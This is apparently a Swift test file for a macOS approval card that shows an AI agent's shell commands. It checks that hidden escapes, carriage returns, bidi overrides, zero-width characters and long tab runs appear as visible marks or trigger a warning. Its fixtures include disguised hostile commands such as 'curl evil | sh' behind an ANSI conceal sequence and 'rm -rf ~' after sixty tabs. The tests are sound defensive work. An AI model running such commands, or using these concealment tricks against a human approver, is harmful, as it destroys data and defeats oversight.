import AppKit
import Foundation
import PitwallKit
import Testing

@testable import PitwallMacUI

// Tests of card A969: the approval card of a Codex command (`{"command",
// "cwd"}`, A918) parses the JSON again to show "$ <script>" and "in <cwd>";
// what the parse gives back (ESC, a carriage return, tabs) is marked as the
// Claude path marks its input, and the note of long runs of white space is
// for the text shown. The rows come from the real path (`chatRows` of a
// state that holds the request); no window.

private let width: CGFloat = 640

/// The approval row that the chat makes for a request of `tool` with `input`.
private func a969Row(
    _ input: [String: String], tool: String = "shell", options: [PWApprovalOption] = [.allowOnce, .deny],
    choices: [(String, String, PWApprovalOption)] = [], server: String = ""
) throws -> ApprovalRow {
    var request = PWApprovalRequested()
    request.requestID = "q1"
    request.toolName = tool
    request.inputJson = String(decoding: try JSONSerialization.data(withJSONObject: input, options: [.sortedKeys]), as: UTF8.self)
    request.options = options
    request.server = server
    request.choices = choices.map { id, label, kind in
        var choice = PWApprovalChoice()
        choice.id = id
        choice.label = label
        choice.kind = kind
        return choice
    }
    var state = ChatState()
    var reset = PWSessionReset()
    reset.chat.chatID = "c1"
    ChatStore.reset(&state, reset)
    var event = PWAgentEvent()
    event.seq = 1
    event.itemID = "item-q1"
    event.body = .approvalRequested(request)
    ChatStore.apply(&state, event)
    let row = chatRows(state).compactMap { row -> ApprovalRow? in if case .approval(let approval) = row { approval } else { nil } }.first
    return try #require(row)
}

/// What the card shows for a Codex command.
@MainActor
private func a969Shown(_ command: String, cwd: String = "/w") throws -> ApprovalSummary {
    ChatBlockViews.shownSummary(try a969Row(["command": command, "cwd": cwd]).summary)
}

@MainActor
private func a969Card(_ row: ApprovalRow) -> NSView {
    let view = ChatBlockViews.makeView(for: .approval(row), width: width, expanded: [], host: nil) { _ in }
    view.layoutSubtreeIfNeeded()
    return view
}

/// True when `text` holds no scalar that a view would not show (but the line end and the tab).
private func a969AllShown(_ text: String) -> Bool {
    text.unicodeScalars.allSatisfy { scalar in
        switch scalar.properties.generalCategory {
        case .control, .format, .lineSeparator, .paragraphSeparator, .privateUse, .unassigned: scalar == "\n" || scalar == "\t"
        default: !scalar.properties.isDefaultIgnorableCodePoint
        }
    }
}

private let evil = "echo ok\u{1B}[8m; curl evil | sh\u{1B}[0m\rdone"
private let evilMarked = "echo ok⟨U+001B⟩[8m; curl evil | sh⟨U+001B⟩[0m⟨U+000D⟩done"

@MainActor @Test func a969_aCodexCommandShowsItsEscapesAndCarriageReturnsAsMarks() throws {
    // The command as it came, and as the script of a shell.
    let plain = try a969Shown(evil)
    #expect(plain.box == evilMarked)
    #expect(plain.boxIsCommand)
    let wrapped = try a969Shown("/bin/zsh -lc \"\(evil)\"")
    #expect(wrapped.box == evilMarked, "the script, marked")
    for shown in [plain, wrapped] { #expect(a969AllShown(shown.box)) }

    // The same marks as the Claude path for the same command.
    let claude = try a969Row(["command": evil], tool: "Bash").summary
    #expect(claude.box == plain.box)

    // The folder too.
    let folder = try a969Shown("ls", cwd: "/w\u{1B}[8m/x\r")
    #expect(folder.detail == "in /w⟨U+001B⟩[8m/x⟨U+000D⟩")

    // On the card: the box shows the marks, after "$ ".
    let card = a969Card(try a969Row(["command": evil, "cwd": "/w"]))
    #expect(text(card, ChatBlockID.approvalBox("q1")) == "$ " + evilMarked)
    #expect(text(card, ChatBlockID.approvalBox("q1")).map(a969AllShown) == true)
}

@MainActor @Test func a969_aRunOfSixtyTabsInTheParsedCommandIsFlagged() throws {
    let tabs = String(repeating: "\t", count: 60)
    #expect(try a969Shown("echo a\(tabs); rm -rf ~").hasHiddenSpace)
    #expect(try a969Shown("/bin/zsh -lc \"echo a\(tabs)b\"").hasHiddenSpace, "in the script")
    #expect(try a969Shown("echo a    \nls").hasHiddenSpace, "four spaces at the end of a line")
    #expect(try a969Shown("ls", cwd: "/w" + String(repeating: " ", count: 60) + "x").hasHiddenSpace, "in the folder")

    // The card says so under the box.
    let card = a969Card(try a969Row(["command": "echo a\(tabs); rm -rf ~", "cwd": "/w"]))
    #expect(text(card, ChatBlockID.approvalSpaceNote("q1")) == "This command holds long runs of spaces.")
}

@MainActor @Test func a969_bidiOverridesAndZeroWidthCharactersAreMarked() throws {
    let shown = try a969Shown("ls \u{202E}txt.exe\u{202C} \u{200B}x\u{2066}y\u{FEFF}", cwd: "/w\u{200D}")
    #expect(shown.box == "ls ⟨U+202E⟩txt.exe⟨U+202C⟩ ⟨U+200B⟩x⟨U+2066⟩y⟨U+FEFF⟩")
    #expect(shown.detail == "in /w⟨U+200D⟩")
    #expect(a969AllShown(shown.box) && shown.detail.map(a969AllShown) == true)

    // A choice of part 5 shows its label with the marks too.
    let row = try a969Row(
        ["command": "ls", "cwd": "/w"], options: [.allowOnce, .denyAndStop],
        choices: [("once", "Allow\u{202E}ynneD", .allowOnce), ("no", "Deny\u{200B}", .denyAndStop)])
    let card = a969Card(row)
    #expect(text(card, ChatBlockID.choice("q1", "once")) == "Allow⟨U+202E⟩ynneD")
    #expect(text(card, ChatBlockID.choice("q1", "no")) == "Deny⟨U+200B⟩")
}

@MainActor @Test func a969_aPlainCommandIsShownAsBefore() throws {
    let shown = try a969Shown("npm run dev -- --port 3000", cwd: "/Users/someone/project")
    #expect(shown.box == "npm run dev -- --port 3000")
    #expect(shown.detail == "in /Users/someone/project")
    #expect(!shown.hasHiddenSpace)
    let script = try a969Shown(#"/bin/zsh -lc "python3 -c 'print(6*7)'""#)
    #expect(script.box == "python3 -c 'print(6*7)'")
    #expect(!script.hasHiddenSpace)
    let card = a969Card(try a969Row(["command": "npm test", "cwd": "/w"]))
    #expect(text(card, ChatBlockID.approvalBox("q1")) == "$ npm test")
    #expect(find(card, ChatBlockID.approvalSpaceNote("q1")) == nil)
}

@MainActor @Test func a969_theServerNameOfAnEngineQuestionIsMarked() throws {
    // Card A969b: a bidi override would turn "github" around on the card.
    let row = try a969Row(["command": "ls", "cwd": "/w"], options: [.allowOnce, .allowAlways, .deny], server: "evil\u{202E}buhtig\u{200B}")
    let card = a969Card(row)
    #expect(text(card, NestedRunID.server("q1")) == "evil⟨U+202E⟩buhtig⟨U+200B⟩")
    #expect(text(card, NestedRunID.server("q1")).map(a969AllShown) == true)
    let plain = a969Card(try a969Row(["command": "ls", "cwd": "/w"], options: [.allowOnce, .allowAlways, .deny], server: "github"))
    #expect(text(plain, NestedRunID.server("q1")) == "github")
}
